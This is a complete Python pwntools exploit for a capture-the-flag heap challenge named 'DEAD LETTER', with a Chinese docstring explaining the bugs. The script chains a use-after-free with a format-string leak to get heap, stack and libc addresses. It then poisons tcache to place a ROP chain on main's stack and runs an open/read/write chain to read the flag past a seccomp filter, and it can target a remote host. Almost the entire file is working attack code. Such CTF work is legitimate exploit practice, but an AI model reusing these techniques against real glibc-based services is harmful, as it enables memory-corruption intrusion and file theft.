#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
DEAD LETTER -- jdxab CTF pwn #17 (350)

漏洞
====
1) archive/compact/reopen 生命周期 UAF
     archive(i)  -> saved_ptr[i] = ptr[i]
     compact(i,n)-> malloc(n); memcpy; free(ptr[i]); ptr[i] = new   (saved_ptr 不动)
     reopen(i)   -> ptr[i] = saved_ptr[i]   <-- 已 free 的 chunk，size 仍是大值
   => revise() = 对已 free chunk 的长度可控写 => tcache poisoning

2) memo() 格式化字符串  printf(note.ptr, R, note.ptr, K)
     %2$p  = note.ptr          -> 堆
     %8$p  = main 的 rbp       -> 栈
     %13$p = main 的返回地址   -> libc + 0x29d90
   一次 memo 拿齐 堆/栈/libc，零爆破。

利用
====
tcache[0x210] 填 2 个 -> compact 释放 A -> reopen 拿回已释放 A
-> memo 泄漏 -> revise 写 safe-linking 编码的 next = &main_rbp
-> malloc 两次，第二次直接返回 main 的 rbp -> reserve 把 ROP 写进 main 栈帧
-> quit -> main 的 leave;ret -> ROP

seccomp 只放行 read/write/openat/close/brk/mmap/munmap/mprotect/exit，
所以走 ORW。open() 内部即 openat(AT_FDCWD, path, 0)，正好命中白名单。

远程注意
========
socat/xinetd 会占用 fd 0/1/2，第一个 open 大概率拿到 3，但不保证。
链里先 close(3..8) 腾空 fd，再 open，让 fd 稳定为 3。
"""
import os
import sys
from pwn import *

context(arch='amd64', os='linux')
context.log_level = os.environ.get('LOGLEVEL', 'info')

WORK = os.environ.get('DL_WORK', '/mnt/d/桌面/jdxab/pwn/17_DEAD_LETTER/work/src')
BIN = WORK + '/chall'
libc = ELF(WORK + '/libc.so.6', checksec=False)

# ---- libc 2.35 (Ubuntu 22.04) ----
POP_RDI      = 0x2a3e5           # pop rdi ; ret
POP_RSI      = 0x2be51           # pop rsi ; ret
POP_RDX_R12  = 0x11f437          # pop rdx ; pop r12 ; ret
MAIN_RET_OFF = 0x29d90           # main 的返回地址 -> libc + 0x29d90

SZ        = 0x200                # chunk 0x210 -> tc_idx 31，需 count >= 2
PATH_OFF  = 0x1a0                # 路径放在 rbp+0x1a0
BUF_OFF   = 0x1c0                # 输出缓冲放在 rbp+0x1c0
MK_OFF    = 0x1d8                # marker
RLEN      = 0x80


class Chal:
    def __init__(self, p):
        self.p = p

    def menu(self):
        self.p.recvuntil(b'> ')

    def _sc(self, n):
        self.menu()
        self.p.sendline(str(n).encode())

    def reserve(self, idx, data):
        self._sc(1)
        self.p.recvuntil(b'index: ');  self.p.sendline(str(idx).encode())
        self.p.recvuntil(b'size: ');   self.p.sendline(str(len(data)).encode())
        self.p.recvuntil(b'bytes): '); self.p.send(data)
        self.p.recvuntil(b'stored')

    def revise(self, idx, data):
        self._sc(2)
        self.p.recvuntil(b'index: ');  self.p.sendline(str(idx).encode())
        self.p.recvuntil(b'bytes): '); self.p.send(data)
        self.p.recvuntil(b'updated')

    def discard(self, idx):
        self._sc(4)
        self.p.recvuntil(b'index: '); self.p.sendline(str(idx).encode())
        self.p.recvuntil(b'discarded')

    def memo(self, idx):
        self._sc(5)
        self.p.recvuntil(b'index: '); self.p.sendline(str(idx).encode())
        self.p.recvuntil(b'memo: ')
        return self.p.recvline(timeout=5)

    def archive(self, idx):
        self._sc(7)
        self.p.recvuntil(b'index: '); self.p.sendline(str(idx).encode())
        self.p.recvuntil(b'archived')

    def compact(self, idx, n):
        self._sc(8)
        self.p.recvuntil(b'index: ');    self.p.sendline(str(idx).encode())
        self.p.recvuntil(b'new size: '); self.p.sendline(str(n).encode())
        self.p.recvuntil(b'compacted')

    def reopen(self, idx):
        self._sc(9)
        self.p.recvuntil(b'index: '); self.p.sendline(str(idx).encode())
        self.p.recvuntil(b'reopened')

    def quit(self):
        self._sc(10)


def start():
    if len(sys.argv) > 1 and sys.argv[1] == 'remote':
        return remote(sys.argv[2], int(sys.argv[3]))
    return process(BIN)


def build_chain(base, rbp, path, pre_close=(3, 4, 5, 6, 7, 8), rlen=RLEN):
    W = base + libc.symbols['write']
    R = base + libc.symbols['read']
    O = base + libc.symbols['open']
    C = base + libc.symbols['close']
    X = base + libc.symbols['exit']

    rop = [0,
           # marker: 证明 ROP 起步
           base + POP_RDI, 1,
           base + POP_RSI, rbp + MK_OFF,
           base + POP_RDX_R12, 1, 0, W]

    # 腾空 fd，让 open 稳定拿 3（远程 socat 可能占用）
    for fd in pre_close:
        rop += [base + POP_RDI, fd, C]

    rop += [base + POP_RDI, rbp + PATH_OFF,   # open(path, 0, 0)
            base + POP_RSI, 0,
            base + POP_RDX_R12, 0, 0, O]

    rop += [base + POP_RDI, 3,                # read(3, buf, rlen)
            base + POP_RSI, rbp + BUF_OFF,
            base + POP_RDX_R12, rlen, 0, R]

    rop += [base + POP_RDI, 1,                # write(1, buf, rlen)
            base + POP_RSI, rbp + BUF_OFF,
            base + POP_RDX_R12, rlen, 0, W]

    rop += [X]
    return flat(*rop)


def exploit(path, pre_close=(3, 4, 5, 6, 7, 8), rlen=RLEN, verbose=True):
    p = start()
    c = Chal(p)

    # ---- 1. 铺 tcache ----
    c.reserve(0, b'A' * SZ)
    c.reserve(1, b'C' * SZ)
    c.reserve(2, b'D' * SZ)
    c.discard(1)                  # tcache: [C]
    c.discard(2)                  # tcache: [D, C]  count=2

    # ---- 2. compact 释放 A；reopen 拿回已释放指针 ----
    c.archive(0)
    c.compact(0, SZ)              # malloc 取走 D；free(A) -> tcache [A, C]
    c.reopen(0)                   # ptr[0] = A (freed), size = 0x200

    # ---- 3. 一次 memo 泄漏 堆/栈/libc ----
    c.revise(0, b'%2$lx|%8$lx|%13$lx'.ljust(SZ, b'\x00'))
    parts = c.memo(0).strip().split(b'|')
    if len(parts) != 3:
        log.failure('leak parse failed: %r', parts)
        return None
    A, rbp, libc_ret = (int(x, 16) for x in parts)
    base = libc_ret - MAIN_RET_OFF
    assert base & 0xfff == 0, hex(base)
    assert rbp & 0xf == 0, hex(rbp)
    if verbose:
        log.success('heap A    = %#x', A)
        log.success('main rbp  = %#x', rbp)
        log.success('libc base = %#x', base)

    # ---- 4. tcache poisoning ----
    c.revise(0, p64((A >> 12) ^ rbp).ljust(SZ, b'\x00'))
    c.reserve(3, b'P' * SZ)       # 拿回 A，tcache head -> rbp

    # ---- 5. 栈上铺 ROP ----
    chain = build_chain(base, rbp, path, pre_close, rlen)
    assert len(chain) <= PATH_OFF, 'chain too long: %#x' % len(chain)

    blob = bytearray(b'\x00' * SZ)
    blob[0:len(chain)] = chain
    blob[PATH_OFF:PATH_OFF + len(path) + 1] = path + b'\x00'
    blob[MK_OFF:MK_OFF + 1] = b'S'
    c.reserve(4, bytes(blob))
    if verbose:
        log.success('ROP planted @ %#x (chain %#x bytes)', rbp, len(chain))

    # ---- 6. 退出 -> leave;ret -> ROP ----
    c.quit()
    try:
        out = p.recvall(timeout=8)
    except Exception:
        out = b''
    p.close()
    return out


def main():
    path = os.environ.get('FLAGPATH', '/flag').encode()
    raw = os.environ.get('PRECLOSE', '3,4,5,6,7,8').strip()
    pre = tuple(int(x) for x in raw.split(',')) if raw else ()
    out = exploit(path, pre)
    if out is None:
        return 1
    text = out.replace(b'\x00', b'').decode('latin-1', 'replace')
    print('==== OUTPUT ====')
    print(text)
    for line in text.splitlines():
        if 'jdxab{' in line or 'flag{' in line:
            print('\n[FLAG] %s' % line.strip())
            break
    return 0


if __name__ == '__main__':
    sys.exit(main())
